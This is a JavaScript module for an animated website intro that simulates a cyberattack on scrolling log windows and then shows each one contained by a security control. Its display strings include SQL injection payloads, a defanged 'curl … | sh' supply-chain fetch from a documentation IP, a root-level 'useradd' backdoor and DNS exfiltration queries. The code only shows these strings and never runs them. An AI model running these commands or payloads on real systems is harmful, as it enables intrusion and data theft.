// Cold open, "Chain of Custody": green bits -> one red bit spreads until the screen is red ->
// attack terminals open everywhere -> one green bit (the defender) spreads back, closing each
// attack with a control and an audit finding -> the closing argument. Simulation only:
// documentation IP ranges (RFC 5737) and example domains.

const GREEN = '#22ff6e', GREEN_HEAD = '#d6ffe4', RED = '#ff3b30', RED_HEAD = '#ffd3cf';

// Seeded random for a repeatable cut.
let s = 20170307;
const rnd = () => ((s = (s * 16807) % 2147483647) / 2147483647);
const pick = (a) => a[(rnd() * a.length) | 0];
const ip = () => pick(['203.0.113.', '198.51.100.', '192.0.2.']) + (10 + ((rnd() * 240) | 0));
const hex = (n) => Array.from({ length: n }, () => 'abcdefghijklmnopqrstuvwxyz234567'[(rnd() * 32) | 0]).join('');

const ATTACKS = [
  { t: 'auth.log · SSH brute force', l: () => `sshd: Failed password for ${pick(['root', 'admin', 'oracle', 'ubuntu', 'git'])} from ${ip()} port ${40000 + ((rnd() * 20000) | 0)}`,
    fix: ['fail2ban: 61 sources banned', 'MFA enforced · lockout control (AC-7) tested', '✓ control evidence filed'], tag: 'CONTAINED · AC-7' },
  { t: 'access.log · SQL injection', l: () => pick([
      `GET /login?user=admin'--  500  ${ip()}`, "GET /search?q=1' UNION SELECT user,hash FROM users--  200",
      `POST /api/orders id=1 OR 1=1  200  (${(rnd() * 9000 + 1000) | 0} rows)`, "GET /item?id=7;WAITFOR DELAY '0:0:5'  504"]),
    fix: ['parameterised queries deployed', 'WAF rule blocking · input validation', '✓ finding logged · owner assigned'], tag: 'REMEDIATED · SI-10' },
  { t: 'mail gateway · credential phishing', l: () => pick([
      'From: "IT Service Desk" <it-support@examp1e.net>', 'Subject: Your password expires today',
      `click hxxps://login.examp1e.net/sso  user ${(rnd() * 90 + 10) | 0}`, `MFA push denied ×${(rnd() * 20 + 3) | 0} ... approved ×1`]),
    fix: ['DMARC p=reject · sender domain blocked', 'sessions revoked · credentials reset', '✓ awareness metric updated'], tag: 'QUARANTINED' },
  { t: 'fs01 · ransomware', l: () => pick([
      'encrypting \\\\fs01\\finance\\Q4_ledger.xlsx', `encrypting \\\\fs01\\legal\\contracts\\NDA_${(rnd() * 9000 + 1000) | 0}.docx`,
      `${(rnd() * 9000 + 1000) | 0} files renamed *.locked`, 'README_RESTORE.txt dropped in 212 folders']),
    fix: ['host isolated by EDR', 'restored from immutable backup', '✓ RPO met · chain of custody kept'], tag: 'RECOVERED · CP-9' },
  { t: 'dns.log · data exfiltration', l: () => `query ${hex(8)}.${hex(6)}.exfil.example  TXT`,
    fix: ['DNS sinkhole · egress filtered', 'affected records scoped', '✓ 72-hour notification clock assessed'], tag: 'CONTAINED · GDPR ART. 33' },
  { t: 'audit.log · privilege escalation', l: () => pick([
      'svc_backup$ sudo -l', '(ALL) NOPASSWD: /usr/bin/tar', 'uid=0(root) gid=0(root) groups=0(root)', 'useradd -o -u 0 sysupdate']),
    fix: ['least privilege enforced', 'sudoers reviewed · access recertified', '✓ segregation-of-duties exception closed'], tag: 'REVOKED · AC-6' },
  { t: 'arpwatch · man-in-the-middle', l: () => pick([
      'flip flop 192.0.2.1  00:1a:2b:3c:4d:5e -> 02:42:de:ad:be:ef', `gateway MAC changed (×${(rnd() * 300) | 0})`,
      'TLS downgrade attempt: portal.example']),
    fix: ['dynamic ARP inspection enabled', 'HSTS enforced', '✓ segmentation rule documented'], tag: 'BLOCKED · SC-7' },
  { t: 'edge · volumetric flood', l: () => `SYN ${(rnd() * 60000 + 20000) | 0} pps · sources ${(rnd() * 3000 + 900) | 0} · checkout 503`,
    fix: ['rate limiting · upstream scrubbing', 'continuity plan invoked within RTO', '✓ incident timeline recorded'], tag: 'MITIGATED · CP-2' },
  { t: 'build · supply chain', l: () => pick([
      'update analytics-sdk 4.2.1 -> 4.2.2', 'signature: UNKNOWN KEY 0xA1C3F09E', 'postinstall: curl -s hxxp://203.0.113.9/p | sh']),
    fix: ['unsigned package blocked', 'SBOM diffed · vendor risk reviewed', '✓ third-party finding raised'], tag: 'BLOCKED · SR-3' },
];

// When each cell turns: one bit, down its own line, then the next line, then everywhere, accelerating.
function spreadTimes(cols, rows, oc, or, { colDelay, accel, vRows, jump }) {
  const start = new Float64Array(cols).fill(Infinity), seed = new Int32Array(cols);
  const queue = [{ c: oc, t: 0, r: or }];
  while (queue.length) {
    let k = 0; for (let i = 1; i < queue.length; i++) if (queue[i].t < queue[k].t) k = i;
    const { c, t, r } = queue.splice(k, 1)[0];
    if (start[c] <= t) continue;
    start[c] = t; seed[c] = r;
    const d = () => colDelay * Math.exp(-t / accel) * (0.5 + rnd());
    const nr = () => Math.max(0, Math.min(rows - 1, r + Math.round((rnd() - 0.5) * rows * 0.5)));
    for (const n of [c - 1, c + 1]) if (n >= 0 && n < cols && start[n] === Infinity) queue.push({ c: n, t: t + d(), r: nr() });
    if (rnd() < jump * Math.min(1, t / accel)) queue.push({ c: (rnd() * cols) | 0, t: t + d() * 2, r: (rnd() * rows) | 0 });
  }
  const out = new Float32Array(cols * rows);
  for (let c = 0; c < cols; c++) for (let r = 0; r < rows; r++) out[c * rows + r] = start[c] + Math.abs(r - seed[c]) / vRows;
  return out;
}

export function runIntro({ onDone }) {
  const intro = document.getElementById('intro');
  const skip = document.getElementById('skip');
  const canvas = intro.querySelector('.rain');
  const ctx = canvas.getContext('2d');
  const small = innerWidth < 760;
  const timers = [];
  const at = (ms, fn) => timers.push(setTimeout(fn, ms));
  let done = false, raf = 0;

  // ---- Rain ----
  const fs = small ? 13 : 16;
  const dpr = Math.min(devicePixelRatio || 1, 1.5);
  let W, H, cols, rows, drops, tRed, tGreen, flipR, flipG;
  function size() {
    W = innerWidth; H = innerHeight;
    canvas.width = W * dpr; canvas.height = H * dpr;
    ctx.setTransform(dpr, 0, 0, dpr, 0, 0);
    ctx.font = `500 ${fs}px "Plex Mono", ui-monospace, Menlo, monospace`;
    ctx.textBaseline = 'top';
    ctx.fillStyle = '#000'; ctx.fillRect(0, 0, W, H);
    cols = Math.ceil(W / fs); rows = Math.ceil(H / fs);
    drops = [];
    for (let c = 0; c < cols; c++) for (let k = 0; k < 2; k++) drops.push({ c, y: -rnd() * rows * 1.5, v: 12 + rnd() * 22, last: -1 });
    flipR = new Uint8Array(cols * rows); flipG = new Uint8Array(cols * rows);
    tRed = spreadTimes(cols, rows, Math.round(cols * 0.38), Math.round(rows * 0.42), { colDelay: 0.6, accel: 1.3, vRows: rows / 1.6, jump: 0.35 });
    tGreen = spreadTimes(cols, rows, Math.round(cols / 2), Math.round(rows / 2), { colDelay: 0.22, accel: 0.8, vRows: rows / 1.1, jump: 0.5 });
  }
  size();

  let redAt = Infinity, greenAt = Infinity, speed = 1, seedR = null, seedG = null, dim = 1;
  const now = () => performance.now() / 1000;
  const cellColor = (idx, head, t) => {
    if (t - greenAt >= tGreen[idx]) return head ? GREEN_HEAD : GREEN;
    if (t - redAt >= tRed[idx]) return head ? RED_HEAD : RED;
    return head ? GREEN_HEAD : GREEN;
  };
  const glyph = () => (rnd() < 0.5 ? '0' : '1');

  let prev = now();
  function draw() {
    raf = requestAnimationFrame(draw);
    const t = now(), dt = Math.min(0.05, t - prev); prev = t;
    ctx.globalAlpha = 1;
    ctx.fillStyle = `rgba(0,0,0,${1 - Math.pow(1 - 0.085, dt * 60)})`;
    ctx.fillRect(0, 0, W, H);
    ctx.globalAlpha = dim;
    for (const d of drops) {
      d.y += d.v * dt * speed;
      const r = Math.floor(d.y);
      if (r !== d.last && r >= 0 && r < rows) {
        if (d.last >= 0 && d.last < rows) { ctx.fillStyle = cellColor(d.c * rows + d.last, false, t); ctx.fillText(glyph(), d.c * fs, d.last * fs); }
        ctx.fillStyle = cellColor(d.c * rows + r, true, t); ctx.fillText(glyph(), d.c * fs, r * fs);
        d.last = r;
      }
      if (d.y > rows + rnd() * 30) { d.y = -rnd() * 12; d.last = -1; d.v = 12 + rnd() * 22; }
    }
    // The fronts: each cell flips the moment the infection, or the fix, reaches it.
    const tr = t - redAt, tg = t - greenAt;
    if (tr >= 0 || tg >= 0) {
      for (let i = 0; i < flipR.length; i++) {
        if (!flipR[i] && tRed[i] <= tr) { flipR[i] = 1; ctx.fillStyle = RED; ctx.fillText(glyph(), ((i / rows) | 0) * fs, (i % rows) * fs); }
        if (!flipG[i] && tGreen[i] <= tg) { flipG[i] = 1; ctx.fillStyle = GREEN; ctx.fillText(glyph(), ((i / rows) | 0) * fs, (i % rows) * fs); }
      }
    }
    // A seed bit glows before it spreads.
    for (const [sd, col] of [[seedR, RED], [seedG, GREEN]]) if (sd) {
      ctx.save(); ctx.shadowColor = col; ctx.shadowBlur = 18; ctx.fillStyle = col;
      ctx.globalAlpha = 0.65 + 0.35 * Math.sin(t * 9);
      ctx.fillText('1', sd[0] * fs, sd[1] * fs); ctx.restore();
    }
  }
  draw();

  // ---- Attack windows ----
  const layer = intro.querySelector('.wins');
  const order = ATTACKS.map((a, i) => i).sort(() => rnd() - 0.5).slice(0, small ? 5 : 9);
  const wins = [];
  function openWindow(n, slot) {
    const a = ATTACKS[n];
    const el = document.createElement('div');
    el.className = 'xwin';
    let x, y, w, h;
    if (small) { w = 90; h = 17; x = 5 + (slot % 2) * 2; y = 8 + slot * 16; }
    else { w = 31; h = 26; x = 2.5 + (slot % 3) * 32.5 + (rnd() - 0.5) * 4; y = 9 + Math.floor(slot / 3) * 28.5 + (rnd() - 0.5) * 5; }
    Object.assign(el.style, { left: x + 'vw', top: y + 'vh', width: w + 'vw', height: h + 'vh' });
    el.innerHTML = '<div class="xbar"><i></i><i></i><i></i><span></span></div><pre></pre>';
    el.querySelector('span').textContent = a.t;
    layer.append(el);
    requestAnimationFrame(() => el.classList.add('on'));
    const pre = el.querySelector('pre');
    const add = (text, cls) => {
      const line = document.createElement('span'); line.textContent = text + '\n'; if (cls) line.className = cls;
      pre.append(line); while (pre.childNodes.length > 16) pre.firstChild.remove();
    };
    let i = 0;
    const iv = setInterval(() => add(a.l(), i++ % 5 === 4 ? 'hot' : ''), 70 + rnd() * 90);
    // The moment the green front reaches the window's centre.
    const c = Math.min(cols - 1, Math.round(((x + w / 2) / 100) * W / fs)), r = Math.min(rows - 1, Math.round(((y + h / 2) / 100) * H / fs));
    wins.push({ el, iv, add, a, when: tGreen[c * rows + r] });
  }
  function secure(w) {
    clearInterval(w.iv);
    w.el.classList.add('secured');
    w.el.querySelector('span').textContent = w.a.tag;
    w.a.fix.forEach((f, k) => setTimeout(() => !done && w.add(f, 'fix'), k * 170));
    setTimeout(() => w.el.classList.add('closing'), 1150);
  }

  // ---- Closing argument ----
  const verdict = intro.querySelector('.verdict');
  const show = (sel) => verdict.querySelector(sel)?.classList.add('on');

  // ---- The cut (seconds) ----
  const R0 = 3.0;                                    // the first red bit
  at(R0 * 1000, () => { seedR = [Math.round(cols * 0.38), Math.round(rows * 0.42)]; });
  at((R0 + 0.9) * 1000, () => { seedR = null; redAt = now(); });
  at((R0 + 2.6) * 1000, () => { intro.classList.add('alarm'); speed = 1.6; });
  order.forEach((n, k) => at((R0 + 3.0 + k * 0.42) * 1000, () => openWindow(n, k)));
  const F = R0 + 3.0 + order.length * 0.42 + 1.6;   // freeze
  at(F * 1000, () => { speed = 0.25; intro.classList.add('freeze'); wins.forEach((w) => clearInterval(w.iv)); });
  at((F + 0.7) * 1000, () => { seedG = [Math.round(cols / 2), Math.round(rows / 2)]; intro.classList.add('counsel'); });
  const G = F + 2.4;                                 // the defender's code spreads
  at(G * 1000, () => {
    seedG = null; greenAt = now(); speed = 1; intro.classList.remove('alarm', 'freeze', 'counsel');
    wins.forEach((w) => timers.push(setTimeout(() => !done && secure(w), w.when * 1000)));
  });
  const V = G + 4.4;                                 // closing argument
  at(V * 1000, () => { dim = 0.3; intro.classList.add('verdicting'); show('.v1'); });
  at((V + 1.6) * 1000, () => show('.v2'));
  at((V + 3.6) * 1000, () => show('.v3'));
  at((V + 5.4) * 1000, () => show('.v4'));
  at((V + 7.0) * 1000, () => show('.v5'));
  at((V + 9.6) * 1000, () => finish());

  function finish() {
    if (done) return; done = true;
    timers.forEach(clearTimeout); wins.forEach((w) => clearInterval(w.iv));
    try { sessionStorage.setItem('introSeen', '1'); } catch { /* storage blocked */ }
    removeEventListener('keydown', onKey); removeEventListener('resize', size);
    intro.classList.add('leaving');
    document.body.classList.remove('intro-active');
    onDone && onDone();
    setTimeout(() => { cancelAnimationFrame(raf); intro.classList.add('gone'); }, 1200);
  }
  const onKey = (e) => { if (e.key === 'Escape') finish(); };
  addEventListener('keydown', onKey);
  addEventListener('resize', size);
  skip.addEventListener('click', finish);
  return finish;
}
